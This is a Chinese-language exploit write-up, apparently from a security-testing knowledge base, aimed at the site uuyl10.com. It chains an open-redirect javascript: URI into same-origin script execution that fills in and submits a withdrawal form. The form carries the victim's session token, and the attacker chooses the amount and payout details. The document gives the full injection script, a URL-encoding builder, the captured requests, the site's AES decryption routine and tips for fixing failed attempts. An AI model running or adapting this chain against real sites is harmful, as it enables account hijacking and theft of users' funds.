# uuyl10.com：单链接 javascript: URI → 同源脚本 → 驱动 /home/withdraw 构造 cashV3 大额提现

## 0. 一句话

静态跳转页 `/pages/open/index.html?to=` 把 query 原样赋给 `location.href` 且不校验 scheme（开放重定向 gadget，见同库 `qtyl001-static-pages-open-redirect-to-windowopen` / `pc-pwa-redirect-from-open-redirect` 的同族判据），因此一条 `javascript:` 链接就能在第一方源内执行任意脚本。脚本在同源 iframe 里拿到真实的 pinia 提现 store，脚本化填表并**对真实 `input[type=file]` 赋 DataTransfer 文件**打通上传组件校验，最终由页面自己的代码发出 `POST /hall/api/finance/certify/cashV3`，请求体里金额与收款地址全部由验证者指定、请求头携带受害者 `newjwt`。

**定性边界**：客户端链路实锤（请求确实被构造并发起、明文可由站点算法还原）；服务端是否校验提现密码/二次验证、是否采信脚本指定的金额与地址——未验证，按「客户端实锤、服务端采信潜在」记录，不宣称到级。

## 1. 前置条件

1. 受害者在目标源已登录：`localStorage['web__lobby__persisted__token']` 内有 `tokenInfos.session_key / jwt_token / userkey`。该值非 HttpOnly，应用把 `jwt_token` 作为请求头 `newjwt` 发送。
2. 该账号的提现配置里存在 LargeWithdraw 通道（服务端 `withdrawInfoV2/V3` 下发 `tabSort[].tabCode === 'withdrawDeposits'`，对应 `withdrawTypeId / accountType = 322`），且已绑定至少一个该类型收款账户。
3. 无需点击后的任何交互：整条链在一次导航内由注入脚本完成；不需要 mock/debug 查询参数。

## 2. 链路

```
GET /pages/open/index.html?to=javascript:<encoded script>
        │  (页面: location.href = to，无 scheme 校验)
        ▼
第一方源内执行脚本
        │  创建 iframe src=/home/withdraw
        ▼
轮询 iframe 的 #app.__vue_app__ → config.globalProperties.$pinia
        │  取 store: withdraw / withdrawalForm
        ▼
activeMethodIndex='withdrawDeposits'; activeAccountType=322
填 phone / meetingPlace / cityAddress / settlement date,time / amount
点数字键盘输入 6 位提现密码
        ▼
给 .large-withdraw-photo-upload input[type=file] 赋 DataTransfer 文件
（派发 input + change）→ fm.largeWithdrawFile.file 落地、按钮 disabled=false
        ▼
click button.apply-withdraw-form-btn
        ├─ POST <API_HOST>/hall/api/backstage/upload   (multipart, newjwt 头)
        └─ POST <API_HOST>/hall/api/finance/certify/cashV3 (AES-CBC base64, x-data-mode: chipher)
```

> `<API_HOST>` 与页面域通常不同（页面 uuyl10.com、接口在另一个 `hall/api` 域）。换目标时从 `withdrawInfoV2` 的真实请求 URL 取，别写死。

## 3. 复现步骤

### 3.1 打点（30 秒）

```bash
curl -sS 'https://<TARGET>/pages/open/index.html' | grep -n "getQueryString('to')\|location.href"
```

判据：内联脚本里 `to` 未经 host/scheme 白名单直接赋给 `location.href`；页面 200。同族页面 `/pages/actions/index.html`（windowOpen）也可做备选跳板。

### 3.2 种子与 sink 拼接

```python
import json, urllib.parse

def sink_url(script):
    # 只对 % & # 做转义，保证 query 不被截断
    inner = "javascript:" + script.replace('%', '%25').replace('&', '%26').replace('#', '%23')
    return 'https://<TARGET>/pages/open/index.html?to=' + inner
```

本地验证时先 `add_init_script` 种入标记 token（真打不用，受害者的 localStorage 本来就在）：

```js
localStorage.setItem('web__lobby__persisted__token', JSON.stringify({
  tokenInfos: {session_key: MARK+'_SK', jwt_token: MARK+'_JWT', userkey: MARK+'_UK', created_time: Date.now()/1000|0},
  expiredUrlToken: ''
}));
```

### 3.3 注入脚本骨架

```js
(async () => {
  const W = window; W.__a = {t: Date.now()};
  const sleep = ms => new Promise(r => setTimeout(r, ms));

  // 1) 同源 iframe
  const fr = document.createElement('iframe');
  fr.style.cssText = 'position:fixed;top:0;left:0;width:1280px;height:1600px;opacity:0.01;z-index:2147483647;border:0';
  fr.src = '/home/withdraw';
  document.body.appendChild(fr);
  W.__a.stage = 'iframe';

  // 2) 等 pinia 与提现配置就绪
  let win, doc, pin, s, fm, t0 = Date.now();
  while (Date.now() - t0 < 160000) {
    try {
      win = fr.contentWindow; doc = win.document;
      const el = doc.querySelector('#app');
      if (el && el.__vue_app__) {
        pin = el.__vue_app__.config.globalProperties.$pinia;
        s  = pin._s.get('withdraw');
        fm = pin._s.get('withdrawalForm');
        if (s && fm && s.userWithdrawInfo && (s.accountList || []).length > 0) break;
      }
    } catch (e) {}
    await sleep(500);
  }
  W.__a.stage = 'boot';

  // 3) 切大额提现通道
  s.activeMethodIndex = 'withdrawDeposits';
  s.activeAccountType = 322;
  s.activeAccountId = undefined;
  fm.formData.accountId = undefined;
  await sleep(3000);   // 通道组件按 activeAccountType 懒加载

  // 4) 填表（必须走原生 setter + input/change，Vue 才认）
  const setv = (el, v) => {
    const d = Object.getOwnPropertyDescriptor(win.HTMLInputElement.prototype, 'value');
    d.set.call(el, v);
    el.dispatchEvent(new win.Event('input',  {bubbles: true}));
    el.dispatchEvent(new win.Event('change', {bubbles: true}));
  };
  const inp = ph => Array.from(doc.querySelectorAll('input'))
                     .find(i => ((i.placeholder || '').toLowerCase()).includes(ph));

  let e = inp('phone number');     if (e) { e.focus(); setv(e, '<PHONE>'); }
  await sleep(400);
  e = inp('meeting location');     if (e) { e.focus(); setv(e, '<PLACE>'); }
  await sleep(300);
  fm.formData.offlineAddress.cityAddress = '<CITY>';

  // 日期/时间选择器：点开 → 点确认
  e = inp('settlement date'); if (e) { e.click(); await sleep(900);
    const c = doc.querySelector('.ui-picker-toolbar__confirm'); if (c) { c.click(); await sleep(900); } }
  e = inp('settlement time'); if (e) { e.click(); await sleep(900);
    const c = doc.querySelector('.ui-picker-toolbar__confirm'); if (c) { c.click(); await sleep(900); } }

  e = inp('min'); if (e) { e.focus(); setv(e, '300'); }   // 金额
  await sleep(500);

  // 5) 6 位提现密码（数字键盘）
  const pi = doc.querySelector('.ui-password-input__item');
  if (pi) {
    pi.click(); await sleep(500);
    for (const ch of '112233') {
      const k = Array.from(doc.querySelectorAll('.ui-number-keyboard-key'))
                     .find(x => (x.innerText || '').trim() === ch);
      if (k) { try { k.dispatchEvent(new win.MouseEvent('mousedown', {bubbles: true})); } catch (x) {}
               k.click(); await sleep(150); }
    }
    if ((fm.formData.passwd || '').length !== 6) fm.formData.passwd = '112233'; // 兜底
  }

  // 6) 关键：对真实 file input 赋 DataTransfer 文件
  const fi = doc.querySelector('.large-withdraw-photo-upload input[type=file]');
  W.__a.fiCount = doc.querySelectorAll('input[type=file]').length;
  const f = new win.File([new win.Uint8Array([137,80,78,71,13,10,26,10,0,0,0,13,73,72,68,82])],
                         '<MARK>.png', {type: 'image/png'});
  const dt = new win.DataTransfer();
  dt.items.add(f);
  fi.files = dt.files;
  fi.dispatchEvent(new win.Event('input',  {bubbles: true}));
  fi.dispatchEvent(new win.Event('change', {bubbles: true}));
  await sleep(1500);
  W.__a.hasFile = !!(fm.largeWithdrawFile && fm.largeWithdrawFile.file instanceof win.File);

  // 7) 提交
  const b = Array.from(doc.querySelectorAll('button'))
                 .find(x => /apply-withdraw-form-btn/.test(x.className));
  W.__a.btn = {dis: b.disabled, txt: b.innerText.slice(0, 28)};
  if (!b.disabled) { b.click(); W.__a.called = 'btn'; }
  W.__a.stage = 'done';
})();
```

> 单行化后用 3.2 的 `sink_url()` 拼接。脚本里出现的 `<PHONE>/<PLACE>/<CITY>/<MARK>` 是占位符，实测要用唯一标记串，便于在请求明文里对账。

### 3.4 观察到的请求

```http
POST https://<API_HOST>/hall/api/backstage/upload HTTP/1.1
Content-Type: multipart/form-data; boundary=...
newjwt: <VICTIM_JWT>
token: <REDACTED_TOKEN>
sitecode: <SITE_CODE>
origin: https://<TARGET>
x-custom-referer: https://<TARGET>/home/withdraw?artex=15465sink

--boundary
Content-Disposition: form-data; name="uploadfile"; filename="<MARK>.png"
Content-Type: image/png
...PNG...
```

```http
POST https://<API_HOST>/hall/api/finance/certify/cashV3 HTTP/1.1
Content-Type: text/plain
newjwt: <VICTIM_JWT>
token: <REDACTED_TOKEN>
sitecode: <SITE_CODE>
x-data-mode: chipher
origin: https://<TARGET>

<base64(AES-CBC(json))>
```

### 3.5 解密对账（站点算法）

```python
import base64, hashlib, json
from Crypto.Cipher import AES

IV = b'5421698523412578'
def dec(body_b64, token):
    raw = base64.b64decode(body_b64)
    key = hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18]
    for data in (raw + b'\x00' * ((16 - len(raw) % 16) % 16), raw):
        try:
            pt = AES.new(key.encode(), AES.MODE_CBC, IV).decrypt(data)
            txt = pt.rstrip(b'\x00').decode('utf-8', 'replace')
            if txt.strip().startswith('{'):
                return json.loads(txt)
        except Exception:
            pass
```

正常应还原出：

```json
{"id":"0","money":"300","isWallet":false,"passwd":"<6位>","accountType":322,
 "twoStepVerifyInfo":null,"authVerify":{},
 "offlineAddress":{"phone":"<PHONE>","cityAddress":"<CITY>","meetingPlace":"<PLACE>",
                   "deliveryDate":<ts>,"userDeliveryCertificate":"https://<TARGET>/siteadmin/skin/<MARK>_UP.png"},
 "time":<ts>}
```

## 4. 判据

- `window.__a.stage === 'done'`、`hasFile === true`、按钮 `disabled === false`。
- 拦截到一条 `POST .../hall/api/finance/certify/cashV3`，头里 `newjwt` 等于受害者的 `jwt_token`，`x-data-mode: chipher`。
- 离线解密出的 `money` 与 `offlineAddress.*` 全字段等于脚本设定值（这就是「脚本指定金额/收款地址」的直接证据）。
- 前置还有一条 `POST .../hall/api/backstage/upload`，multipart 里 `name="uploadfile"` 的文件名/内容可控，返回 URL 写回 `offlineAddress.userDeliveryCertificate`。
- **阴性对照（必须做）**：
  - `amount=250`（非 100 整数倍，且已注入文件）→ 按钮 `ui-button--disabled`、`disabled=true`、cashV3 条数为 0；
  - `amount=300` 但不注入文件 → `hasFile=false`、按钮可能看似可用但 cashV3 条数为 0。

## 5. 常见失败原因

1. **在 store 里造 File 不算数**：上传子组件只认自己 `<input>` 的本地 File 状态（`change` 事件里落 `store.largeWithdrawFile.file`）。直接 `fm.largeWithdrawFile.file = new File(...)` 或 `page.set_input_files` 之外的方式常常不触发校验，按钮仍禁用。正确做法是对真实 file input 赋 `DataTransfer` 再派发 `input`+`change`。
2. **上一轮「机制不可行」的误判**：曾经失败是注入脚本自身 `ReferenceError`（变量未定义），被误读为机制不通；换写法即通。
3. **金额规则**：大额分支的 `amountVerification` 必须返回 boolean，金额需为 100 的整数倍；否则按钮禁用、不发请求。
4. **通道没切过去**：只改 `activeMethodIndex` 不改 `activeAccountType=322`（或反之），大额表单不会渲染；切换后要等组件懒加载（约 2–3 秒）再找输入框。
5. **pinia 没就绪**：`accountList` 为空说明 `withdrawInfoV2/V3` 还没回来，脚本要轮询而不是固定 sleep。
6. **query 转义**：`javascript:` 脚本里的 `%`、`&`、`#` 必须转义，否则 `to` 被截断，页面只是普通跳转。
7. **跨源 API**：页面域与 API 域不同时，本地 harness 要给 OPTIONS 返回 204 + 允许头，否则 preflight 失败看不到 cashV3。
8. **`page.set_input_files` 的适用性**：若用 Playwright 原生 API，需要能定位到 iframe 内元素；`DataTransfer` 方案在脚本内闭环，不依赖测试框架。

## 6. 与相邻条目的关系

- 跳板页本身的缺陷（`/pages/open/index.html?to=` 未校验 scheme / `pc-pwa-redirect?from=`）见同库 `qtyl001-static-pages-open-redirect-to-windowopen`、`pc-pwa-redirect-from-open-redirect`；本条是**利用面**（同源执行后如何构造提现），不是重复。
- 同类站点的 postMessage/XSS 链（`wg-lobby-*`、`uuyl10` 多条）给的是另一条拿到同源执行的路径；本条只依赖一条第一方链接，不需要受害者页面/点击。

## 7. 产物与出处

- 任务 task#241 / finding#357（verdict=verified、status=confirmed）
- harness：`/opt/artex/data/tasks/241/i15465/harness8.py`
- 正向：`run_iframe_20261110T132634Z.json`（stage=done、hasFile=true、btn.dis=false、cash[0]=cashV3、dec[0].plain money=300）
- 阴性：`run_iframe_20261110T132718Z.json`（amount=250 → 禁用、cashN=0）、`run_iframe_20261110T132835Z.json`（无文件 → hasFile=false、cashN=0）
